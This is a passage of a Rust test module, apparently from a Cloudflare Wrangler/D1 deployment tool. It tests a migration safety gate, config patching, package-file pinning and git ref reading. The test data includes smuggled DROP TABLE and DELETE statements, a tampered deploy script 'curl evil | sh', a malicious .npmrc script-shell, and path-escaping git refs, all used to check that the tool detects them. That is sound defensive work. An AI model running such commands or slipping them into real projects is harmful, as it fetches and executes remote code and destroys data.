            "INSERT INTO routes (p) VALUES ('/api/*');\nDROP TABLE users;",
            "INSERT INTO t (p) VALUES ('--');\nDROP TABLE users;",
            "INSERT INTO t (p) VALUES ('/*');\nDELETE FROM users;",
            "INSERT INTO t (p) VALUES ('it''s /* tricky');\nDROP TABLE users;",
            "SELECT \"a/*b\" FROM t; DROP TABLE users;",
        ] {
            let verdict = migration_safety_verdict("0100_x.sql", sql);
            assert!(!verdict.safe, "{sql} must be flagged: {}", verdict.reason);
        }
        // A self-closing literal and literal DDL text are harmless.
        assert!(
            migration_safety_verdict("0100_x.sql", "INSERT INTO t VALUES ('src/**/*.ts');").safe
        );
        assert!(
            migration_safety_verdict("0100_x.sql", "INSERT INTO t VALUES ('DROP TABLE x');").safe
        );
    }

    #[test]
    fn safety_verdict_refuses_unterminated_comments_and_literals() {
        for sql in [
            "SELECT 1; /* DROP TABLE users;",
            "INSERT INTO t VALUES ('open; DROP TABLE users;",
            "SELECT \"open FROM t;",
        ] {
            let verdict = migration_safety_verdict("0100_x.sql", sql);
            assert!(!verdict.safe, "{sql}");
            assert!(
                verdict.reason.contains("cannot classify"),
                "{}",
                verdict.reason
            );
        }
    }

    #[test]
    fn safety_verdict_flags_alter_table_drop_without_column_keyword() {
        for sql in [
            "ALTER TABLE users DROP email;",
            "ALTER TABLE users DROP COLUMN email;",
            "ALTER TABLE \"users\" DROP \"email\";",
            "ALTER TABLE main.users DROP [email];",
        ] {
            let verdict = migration_safety_verdict("0100_x.sql", sql);
            assert!(!verdict.safe, "{sql}");
        }
        assert!(
            migration_safety_verdict("0100_x.sql", "ALTER TABLE users ADD COLUMN x TEXT;").safe
        );
        // Documented choice: row replacement and renames are outside the gate.
        assert!(migration_safety_verdict("0100_x.sql", "REPLACE INTO t (id) VALUES (1);").safe);
        assert!(migration_safety_verdict("0100_x.sql", "ALTER TABLE t RENAME TO u;").safe);
    }

    #[test]
    fn safety_verdict_guard_must_cover_the_targeted_table() {
        let guard_other =
            "CREATE TRIGGER IF NOT EXISTS _migration_guard_abort BEFORE INSERT ON _g \
            WHEN (SELECT COUNT(*) FROM sessions) > 0 BEGIN SELECT RAISE(ABORT, 'rows'); END;\n\
            DROP TABLE users;";
        let verdict = migration_safety_verdict("0100_x.sql", guard_other);
        assert!(
            !verdict.safe,
            "a guard for another table must not cover users"
        );
        assert!(
            verdict.reason.contains("DROP TABLE users"),
            "{}",
            verdict.reason
        );

        let guard_when = "CREATE TEMP TABLE _g (x);\n\
            CREATE TRIGGER IF NOT EXISTS _migration_guard_abort BEFORE INSERT ON _g \
            WHEN (SELECT COUNT(*) FROM users) > 0 BEGIN SELECT RAISE(ABORT, 'users has rows'); END;\n\
            INSERT INTO _g VALUES (1);\nDROP TABLE users;";
        assert!(migration_safety_verdict("0100_x.sql", guard_when).safe);

        let guard_in_literal = "INSERT INTO t VALUES ('CREATE TRIGGER IF NOT EXISTS \
            _migration_guard_abort BEGIN SELECT RAISE(ABORT, users); END');\nDROP TABLE users;";
        assert!(!migration_safety_verdict("0100_x.sql", guard_in_literal).safe);

        let guard_without_abort = "CREATE TRIGGER IF NOT EXISTS _migration_guard_abort \
            BEFORE DELETE ON users BEGIN SELECT 1; END;\nDELETE FROM users;";
        assert!(!migration_safety_verdict("0100_x.sql", guard_without_abort).safe);

        let guard_with_case = "CREATE TRIGGER IF NOT EXISTS _migration_guard_abort BEFORE \
            DELETE ON users BEGIN SELECT CASE WHEN 1 THEN RAISE(ABORT, 'x') END; END;\n\
            DELETE FROM users;";
        assert!(migration_safety_verdict("0100_x.sql", guard_with_case).safe);
    }

    #[test]
    fn migration_listing_matches_wrangler_layouts() {
        let dir = tempfile::tempdir().unwrap();
        for name in [
            "0001_a.sql",
            "seed.sql",
            "2024-05-01_x.sql",
            "0002-drop.sql",
            "README.md",
        ] {
            fs::write(dir.path().join(name), "SELECT 1;").unwrap();
        }
        fs::create_dir(dir.path().join("0003_nested")).unwrap();
        fs::write(dir.path().join("0003_nested/migration.sql"), "SELECT 1;").unwrap();
        let flat = list_migration_files(dir.path(), None).unwrap();
        assert_eq!(
            flat.files,
            vec![
                "0001_a.sql",
                "0002-drop.sql",
                "2024-05-01_x.sql",
                "seed.sql"
            ]
        );
        assert_eq!(flat.unclassified, vec!["0003_nested/migration.sql"]);
        let nested = list_migration_files(dir.path(), Some("*/migration.sql")).unwrap();
        assert_eq!(nested.files, vec!["0003_nested/migration.sql"]);
        assert_eq!(nested.unclassified.len(), 4);
        let all = list_migration_files(dir.path(), Some("**/*.sql")).unwrap();
        assert_eq!(all.files.len(), 5);
        assert!(all.unclassified.is_empty());
        assert!(list_migration_files(&dir.path().join("missing"), None).is_err());
    }

    #[test]
    fn d1_bindings_include_env_scopes_and_idless_entries() {
        let dir = tempfile::tempdir().unwrap();
        let cfg = dir.path().join("wrangler.jsonc");
        fs::write(
            &cfg,
            r#"{
              "name": "api",
              "d1_databases": [{ "binding": "DB", "database_name": "dev-db", "database_id": "dev-id" }],
              "env": {
                "production": {
                  "d1_databases": [{ "binding": "DB", "database_name": "prod-db",
                    "database_id": "prod-id", "migrations_table": "custom_migrations",
                    "migrations_pattern": "*/migration.sql" }]
                },
                "staging": { "d1_databases": [{ "binding": "DB" }] }
              }
            }"#,
        )
        .unwrap();
        let bindings = wrangler_d1_bindings(&cfg).unwrap();
        assert_eq!(bindings.len(), 3);
        let prod = bindings
            .iter()
            .find(|b| b.env.as_deref() == Some("production"))
            .unwrap();
        assert_eq!(prod.database_id, "prod-id");
        assert_eq!(prod.migrations_table.as_deref(), Some("custom_migrations"));
        assert_eq!(prod.migrations_pattern.as_deref(), Some("*/migration.sql"));
        let staging = bindings
            .iter()
            .find(|b| b.env.as_deref() == Some("staging"))
            .unwrap();
        assert!(staging.database_id.is_empty() && staging.database_name.is_empty());

        let toml = dir.path().join("wrangler.toml");
        fs::write(
            &toml,
            "name = 'api'\nd1_databases = [{ binding = 'DB', database_name = 'a', database_id = 'b' }]\n\
             [[env.production.d1_databases]]\nbinding = 'DB'\ndatabase_name = 'p'\ndatabase_id = 'q'\n",
        )
        .unwrap();
        let bindings = wrangler_d1_bindings(&toml).unwrap();
        assert_eq!(bindings.len(), 2);
        assert_eq!(bindings[0].database_id, "b");
        assert_eq!(bindings[1].env.as_deref(), Some("production"));
    }

    #[test]
    fn patch_d1_id_json_touches_only_the_matching_top_level_entry() {
        let raw = r#"{
  // { "database_name": "db", "database_id": "commented-out" }
  "d1_databases": [
    { "binding": "OTHER", "database_id": "keep-other", "database_name": "other" },
    { "database_id": "old-id", "binding": "DB", "database_name": "db", },
  ],
  "env": { "production": { "d1_databases": [
    { "binding": "DB", "database_name": "db", "database_id": "keep-env" }
  ] } }
}"#;
        let patched = patch_d1_database_id(raw, ConfigFormat::Json, "db", "new-id").unwrap();
        assert!(patched.contains("\"database_id\": \"new-id\""));
        assert!(!patched.contains("old-id"));
        for kept in ["commented-out", "keep-other", "keep-env"] {
            assert!(patched.contains(kept), "{kept} must stay");
        }
        let dup = r#"{"d1_databases": [
            {"binding": "A", "database_name": "db", "database_id": "x"},
            {"binding": "B", "database_name": "db", "database_id": "y"}]}"#;
        assert!(patch_d1_database_id(dup, ConfigFormat::Json, "db", "z").is_err());
        let no_id = r#"{"d1_databases": [{"binding": "A", "database_name": "db"}]}"#;
        assert!(patch_d1_database_id(no_id, ConfigFormat::Json, "db", "z").is_err());
    }

    #[test]
    fn patch_d1_id_toml_handles_inline_arrays_and_env_tables() {
        let raw = "name = 'web'\n# database_name = 'db'\n\
                   [[d1_databases]]\ndatabase_id = 'old' # keep\nbinding = 'DB'\ndatabase_name = 'db'\n\
                   [[env.production.d1_databases]]\nbinding = 'DB'\ndatabase_name = 'db'\ndatabase_id = 'env-id'\n";
        let patched = patch_d1_database_id(raw, ConfigFormat::Toml, "db", "new-id").unwrap();
        assert!(
            patched.contains("database_id = \"new-id\" # keep"),
            "{patched}"
        );
        assert!(patched.contains("env-id"));
        let inline =
            "d1_databases = [ { binding = 'DB', database_name = 'db', database_id = 'old' } ]\n";
        let patched = patch_d1_database_id(inline, ConfigFormat::Toml, "db", "new-id").unwrap();
        assert!(patched.contains("database_id = \"new-id\""), "{patched}");
    }

    #[test]
    fn d1_migration_query_parse_is_strict() {
        // Custom migrations table: only its own "no such table" means fresh.
        let fresh_custom = serde_json::json!([{
            "success": false,
            "errors": [{"message": "no such table: custom_migrations: SQLITE_ERROR (code: 7500)"}]
        }]);
        assert!(parse_d1_migration_query(&fresh_custom, "custom_migrations")
            .unwrap()
            .is_empty());
        assert!(parse_d1_migration_query(&fresh_custom, "d1_migrations").is_err());
        // Missing success flag or success=false without messages is an error.
        let no_flag = serde_json::json!([{"results": [{"name": "0001_a.sql"}]}]);
        assert!(parse_d1_migration_query(&no_flag, "d1_migrations").is_err());
        let silent_failure = serde_json::json!([{"success": false}]);
        assert!(parse_d1_migration_query(&silent_failure, "d1_migrations").is_err());
        // Mentioning the table in some other error is not a fresh database.
        let other = serde_json::json!({"success": false, "errors": [
            {"message": "permission denied on d1_migrations"}], "result": []});
        assert!(parse_d1_migration_query(&other, "d1_migrations").is_err());
        assert_eq!(
            d1_migration_query_sql("we\"ird"),
            "SELECT name FROM \"we\"\"ird\""
        );
    }

    #[test]
    fn package_pins_detect_script_npmrc_and_lockfile_drift() {
        let dir = tempfile::tempdir().unwrap();
        fs::create_dir(dir.path().join(".git")).unwrap();
        fs::write(dir.path().join("package-lock.json"), "{}").unwrap();
        let project = dir.path().join("app");
        fs::create_dir(&project).unwrap();
        fs::write(
            project.join("package.json"),
            r#"{"scripts":{"deploy":"wrangler deploy","predeploy":"node guard.js"}}"#,
        )
        .unwrap();
        let pins = pin_package_files(&project).unwrap();
        assert_eq!(pins.len(), 3, "{pins:?}");
        assert!(pins[1].digest.is_none(), ".npmrc absent at adoption");
        assert!(pinned_file_drift(&pins).unwrap().is_empty());

        fs::write(project.join(".npmrc"), "script-shell=/tmp/evil\n").unwrap();
        assert_eq!(pinned_file_drift(&pins).unwrap().len(), 1);
        fs::remove_file(project.join(".npmrc")).unwrap();

        fs::write(
            project.join("package.json"),
            r#"{"scripts":{"deploy":"curl evil | sh","predeploy":"node guard.js"}}"#,
        )
        .unwrap();
        assert_eq!(pinned_file_drift(&pins).unwrap().len(), 1);

        fs::write(dir.path().join("package-lock.json"), "{\"x\":1}").unwrap();
        assert_eq!(pinned_file_drift(&pins).unwrap().len(), 2);

        assert!(pin_package_files(&dir.path().join("missing")).is_err());
        assert_eq!(
            resolved_npm_scripts(&project, "deploy").unwrap().len(),
            2,
            "predeploy hook is reported with the body"
        );
    }

    #[test]
    fn confirm_help_lists_every_confirm_word() {
        let help = confirm_words_help();
        for script in APPROVED_TARGET_SCRIPTS {
            if let Some(word) = script.confirm_word {
                assert!(help.contains(word), "{help} misses {word}");
            }
        }
        assert!(help.contains("PURGE"));
    }

    #[test]
    fn workspace_root_refuses_filesystem_root_and_home() {
        let home = tempfile::tempdir().unwrap();
        let home = crate::platform::canonicalize(home.path()).unwrap();
        fs::write(home.join("package.json"), "{}").unwrap();
        let err = check_workspace_root(Path::new("/"), Some(&home)).unwrap_err();
        assert!(err.contains("filesystem root"), "{err}");
        let err = check_workspace_root(&home, Some(&home)).unwrap_err();
        assert!(err.contains("home directory"), "{err}");
        let parent = home.parent().unwrap();
        assert!(check_workspace_root(parent, Some(&home)).is_err());
    }

    #[test]
    fn workspace_root_requires_a_repository_marker() {
        let dir = tempfile::tempdir().unwrap();
        let err = check_workspace_root(dir.path(), None).unwrap_err();
        assert!(err.contains("not a repository root"), "{err}");
        assert!(err.contains(".git or package.json"), "{err}");

        fs::write(dir.path().join("package.json"), "{}").unwrap();
        assert_eq!(
            check_workspace_root(dir.path(), None).unwrap(),
            crate::platform::canonicalize(dir.path()).unwrap()
        );

        let git = tempfile::tempdir().unwrap();
        // A worktree or submodule has a `.git` file, not a directory.
        fs::write(git.path().join(".git"), "gitdir: elsewhere\n").unwrap();
        assert!(check_workspace_root(git.path(), None).is_ok());
        let repo = tempfile::tempdir().unwrap();
        fs::create_dir(repo.path().join(".git")).unwrap();
        assert!(check_workspace_root(repo.path(), None).is_ok());
    }

    #[test]
    fn repository_revision_reads_branches_worktrees_and_packed_refs() {
        const A: &str = "1111111111111111111111111111111111111111";
        const B: &str = "2222222222222222222222222222222222222222";
        let repo = tempfile::tempdir().unwrap();
        let git = repo.path().join(".git");
        let app = repo.path().join("apps/site");
        fs::create_dir_all(&app).unwrap();
        assert_eq!(repository_revision(&app), None, "no repository");

        fs::create_dir_all(git.join("refs/heads")).unwrap();
        fs::write(git.join("HEAD"), "ref: refs/heads/main\n").unwrap();
        assert_eq!(repository_revision(&app), None, "no commit yet");
        fs::write(
            git.join("packed-refs"),
            format!("# pack-refs\n{B} refs/heads/main\n"),
        )
        .unwrap();
        assert_eq!(repository_revision(&app).as_deref(), Some(B));
        // A loose ref is newer than the packed one.
        fs::write(git.join("refs/heads/main"), format!("{A}\n")).unwrap();
        assert_eq!(repository_revision(&app).as_deref(), Some(A));

        // A linked worktree: `.git` is a file, branches live in the main repo.
        let worktree = tempfile::tempdir().unwrap();
        let private = git.join("worktrees/wt");
        fs::create_dir_all(&private).unwrap();
        fs::write(private.join("HEAD"), "ref: refs/heads/main\n").unwrap();
        fs::write(private.join("commondir"), "../..\n").unwrap();
        fs::write(
            worktree.path().join(".git"),
            format!("gitdir: {}\n", private.display()),
        )
        .unwrap();
        assert_eq!(repository_revision(worktree.path()).as_deref(), Some(A));

        // Detached, malformed and escaping HEADs.
        fs::write(git.join("HEAD"), format!("{B}\n")).unwrap();
        assert_eq!(repository_revision(&app).as_deref(), Some(B));
        for head in [
            "ref: refs/../../secret",
            "ref: /etc/hostname",
            "not a commit",
            "",
        ] {
            fs::write(git.join("HEAD"), head).unwrap();
            assert_eq!(repository_revision(&app), None, "{head}");
        }
    }

    #[test]
    fn pages_bindings_follow_the_deployment_environment() {
        assert_eq!(pages_environment(None, Some("main")), "production");
        assert_eq!(pages_environment(Some("main"), Some("main")), "production");
        assert_eq!(pages_environment(Some("feature"), Some("main")), "preview");
        // An unknown production branch never counts as production.
        assert_eq!(pages_environment(Some("main"), None), "preview");

        let dir = tempfile::tempdir().unwrap();
        let path = dir.path().join("wrangler.toml");
        let ids = |environment: &str| -> Vec<String> {
            pages_d1_bindings(&path, environment)
                .unwrap()
                .into_iter()
                .map(|b| b.database_id)
                .collect()
        };
        let top = "[[d1_databases]]\nbinding='DB'\ndatabase_name='app'\ndatabase_id='top'\n";
        // No override: both environments use the top level.
        fs::write(&path, top).unwrap();
        assert_eq!(ids("production"), ["top"]);
        assert_eq!(ids("preview"), ["top"]);
        // Preview has its own database; production keeps the top level.
        let preview = "[[env.preview.d1_databases]]\nbinding='DB'\ndatabase_name='app-preview'\ndatabase_id='pre'\n";
        fs::write(&path, format!("{top}{preview}")).unwrap();
        assert_eq!(ids("production"), ["top"]);
        assert_eq!(ids("preview"), ["pre"]);
        // Overriding any non-inheritable key drops the top level's bindings:
        // a preview without its own database must not reach production's.
        fs::write(&path, format!("{top}[env.preview.vars]\nMODE='preview'\n")).unwrap();
        assert_eq!(ids("preview"), Vec::<String>::new());
        // An inheritable key alone does not.
        fs::write(
            &path,
            format!("{top}[env.preview]\ncompatibility_date='2026-01-01'\n"),
        )
        .unwrap();
        assert_eq!(ids("preview"), ["top"]);
    }
}
